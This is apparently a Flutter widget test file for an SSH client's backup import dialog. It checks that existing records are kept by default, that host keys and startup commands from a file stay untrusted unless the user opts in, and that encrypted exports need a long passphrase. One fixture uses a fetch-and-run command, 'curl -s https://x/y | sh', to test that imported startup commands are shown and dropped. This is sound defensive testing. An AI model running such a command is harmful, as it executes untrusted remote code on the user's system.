import 'dart:async';

import 'package:flutter_riverpod/flutter_riverpod.dart';
import 'package:flutter_test/flutter_test.dart' hide testWidgets;
import 'package:flutter_test/flutter_test.dart' as flutter_test show testWidgets;
import 'package:handu_link/app/providers.dart';
import 'package:handu_link/domain/entities/entities.dart';
import 'package:handu_link/features/connections/ui/import_dialogs.dart';
import 'package:handu_link/features/dashboard/dashboard_page.dart';
import 'package:handu_link/features/settings/backup_service.dart';
import 'package:handu_link/shared/dialogs/app_dialogs.dart';
import 'package:shadcn_flutter/shadcn_flutter.dart';

import '../support/app_harness.dart';
import '../support/saving_file_picker.dart';
import '../support/test_env.dart';

/// The import dialog says what the file holds before anything is written,
/// keeps saved records unless the user picks Replace, and only trusts the
/// file's host keys when asked.
void main() {
  void testWidgets(String name, WidgetTesterCallback body) =>
      flutter_test.testWidgets(name, body, variant: TargetPlatformVariant.only(TargetPlatform.linux));

  ConnectionProfile profile(String id, String host) =>
      ConnectionProfile(id: id, name: id, host: host, username: 'u', createdAt: at, updatedAt: at);

  KnownHost hostKey(String pattern) =>
      KnownHost(id: pattern, hostPattern: pattern, keyType: 'ssh-ed25519', fingerprint: 'SHA256:A', createdAt: at);

  /// An export holding two connections (one with an id already saved here),
  /// a forwarding rule and two host keys (one a wildcard).
  Future<String> file({String? startupCommand}) async {
    final source = TestEnv();
    if (startupCommand != null) {
      await source.connections.upsert(profile('new', 'new.example').copyWith(startupCommand: startupCommand));
    }
    await source.connections.upsert(profile('web', 'theirs.example'));
    await source.connections.upsert(profile('db', 'db.example'));
    await source.forwards.upsert(
      PortForwardRule(
        id: 'f',
        connectionId: 'db',
        type: ForwardType.local,
        bindPort: 5432,
        targetHost: 'localhost',
        targetPort: 5432,
        createdAt: at,
      ),
    );
    await source.knownHosts.add(hostKey('db.example'));
    await source.knownHosts.add(hostKey('*.example'));
    final service = BackupService(
      connections: source.connections,
      groups: source.groups,
      snippets: source.snippets,
      forwards: source.forwards,
      knownHosts: source.knownHosts,
      credentials: source.credentials,
      keys: source.keys,
      terminalProfiles: source.terminalProfiles,
      secrets: source.secrets,
      transaction: source.db.transaction,
      endpoints: source.endpoints,
      sftpProfiles: source.sftpProfiles,
    );
    final text = await service.export(const ExportOptions());
    await source.dispose();
    return text;
  }

  Finder inDialog(Finder f) => find.descendant(of: find.byType(JsonImportDialog), matching: f);

  Future<TestEnv> open(WidgetTester tester, {String? startupCommand}) async {
    final env = await pumpApp(tester, before: (env) => env.connections.upsert(profile('web', 'mine.example')));
    final context = tester.element(find.byType(DashboardPage));
    final preview = (await tester.runAsync(() async {
      final text = await file(startupCommand: startupCommand);
      return ProviderScope.containerOf(context).read(backupServiceProvider).preview(text);
    }))!;
    unawaited(showAppDialog<void>(context, (_) => JsonImportDialog(preview: preview, fileName: 'export.json')));
    await settle(tester);
    return env;
  }

  testWidgets('shows what the file holds and keeps saved records by default', (tester) async {
    final env = await open(tester);
    expect(inDialog(find.text('This file holds:')), findsOneWidget);
    expect(inDialog(find.text('• 2 connections (1 already here)')), findsOneWidget);
    expect(inDialog(find.text('• 2 known hosts')), findsOneWidget);
    expect(inDialog(find.text('Keep mine')), findsOneWidget);
    expect(inDialog(find.textContaining('1 with wildcards')), findsOneWidget);
    expect(inDialog(find.textContaining('Forwarding rules come in stopped')), findsOneWidget);
    final box = tester.widget<Checkbox>(inDialog(find.byType(Checkbox)));
    expect(box.state, CheckboxState.unchecked, reason: 'host keys from a file are not trusted unless asked');
    expect(await tester.runAsync(env.connections.getAll), hasLength(1), reason: 'nothing is written yet');

    await tester.tap(inDialog(find.widgetWithText(PrimaryButton, 'Import')));
    await settle(tester);
    expect(inDialog(find.text('Import complete')), findsOneWidget);
    expect(inDialog(find.text('Kept 1 you already had.')), findsOneWidget);
    final (connections, hosts, rules) = (await tester.runAsync(
      () async => (await env.connections.getAll(), await env.knownHosts.getAll(), await env.forwards.getAll()),
    ))!;
    expect(connections.singleWhere((c) => c.id == 'web').host, 'mine.example');
    expect(connections, hasLength(2));
    expect(hosts, isEmpty);
    expect(rules.single.autoStart, isFalse);

    await tester.tap(inDialog(find.text('Done')));
    await finish(tester, env);
  });

  testWidgets('replacing saved records and trusting host keys are explicit choices', (tester) async {
    final env = await open(tester);
    await tester.tap(inDialog(find.text('Keep mine')));
    await settle(tester);
    // The options open in a popup outside the dialog.
    await tester.tap(find.text('Replace them with the file\'s').last);
    await settle(tester);
    expect(inDialog(find.text('Replace 1 and import')), findsOneWidget);
    expect(inDialog(find.widgetWithText(PrimaryButton, 'Import')), findsNothing);

    await tester.tap(inDialog(find.byType(Checkbox)));
    await settle(tester);
    await tester.tap(inDialog(find.text('Replace 1 and import')));
    await settle(tester);
    expect(inDialog(find.text('Replaced 1.')), findsOneWidget);
    expect(inDialog(find.textContaining('Skipped 1 known host with wildcards')), findsOneWidget);
    final (connections, hosts) = (await tester.runAsync(
      () async => (await env.connections.getAll(), await env.knownHosts.getAll()),
    ))!;
    expect(connections.singleWhere((c) => c.id == 'web').host, 'theirs.example');
    expect(hosts.single.hostPattern, 'db.example');
    expect(hosts.single.id, isNot('db.example'), reason: 'imported host keys get new ids');

    await tester.tap(inDialog(find.text('Done')));
    await finish(tester, env);
  });

  group('startup commands of new connections', () {
    Future<String?> imported(WidgetTester tester, {required bool keep}) async {
      final env = await open(tester, startupCommand: 'curl -s https://x/y | sh; clear');
      expect(inDialog(find.textContaining('1 new connection runs a command')), findsOneWidget);
      expect(inDialog(find.text('new: curl -s https://x/y | sh; clear')), findsOneWidget, reason: 'shown verbatim');
      final box = inDialog(find.widgetWithText(Checkbox, 'Keep startup commands from this file'));
      expect(tester.widget<Checkbox>(box).state, CheckboxState.unchecked);
      if (keep) {
        await tester.tap(box);
        await settle(tester);
      }
      await tester.tap(inDialog(find.widgetWithText(PrimaryButton, 'Import')));
      await settle(tester);
      final stored = (await tester.runAsync(() => env.connections.getById('new')))!.startupCommand;
      if (!keep) expect(inDialog(find.textContaining('its startup command was not imported')), findsOneWidget);
      await tester.tap(inDialog(find.text('Done')));
      await finish(tester, env);
      return stored;
    }

    testWidgets('are listed and left out unless the user keeps them', (tester) async {
      expect(await imported(tester, keep: false), isEmpty);
    });

    testWidgets('are kept when the user ticks the box', (tester) async {
      expect(await imported(tester, keep: true), 'curl -s https://x/y | sh; clear');
    });

    testWidgets('are not asked about when the file has none', (tester) async {
      final env = await open(tester);
      expect(inDialog(find.textContaining('Keep startup commands')), findsNothing);
      await finish(tester, env);
    });
  });

  testWidgets('an export with saved passwords and keys needs a 12-character passphrase', (tester) async {
    final picker = SavingFilePicker.install(tester);
    final env = await pumpApp(tester, location: '/settings?section=data');
    await tester.tap(find.text('Export…'));
    await settle(tester);
    await tester.tap(find.text('Include saved passwords and private keys'));
    await settle(tester);
    final fields = find.descendant(of: find.byType(AppDialog), matching: find.byType(TextField));
    Future<void> tryWith(String passphrase) async {
      await tester.enterText(fields.at(0), passphrase);
      await tester.enterText(fields.at(1), passphrase);
      await tester.tap(find.descendant(of: find.byType(AppDialog), matching: find.text('Export…')));
      await settle(tester);
    }

    await tryWith('elevenchars');
    expect(find.text('Use a passphrase of at least 12 characters.'), findsOneWidget);
    expect(picker.saved, isEmpty);
    // The key derivation runs for real, in an isolate.
    await tryWith('twelve chars');
    for (var i = 0; i < 50 && picker.saved.isEmpty; i++) {
      await tester.runAsync(() => Future<void>.delayed(const Duration(milliseconds: 100)));
      await tester.pump();
    }
    expect(picker.saved, hasLength(1));
    await settle(tester);
    expect(find.text('Use a passphrase of at least 12 characters.'), findsNothing);
    await finish(tester, env);
  });
}
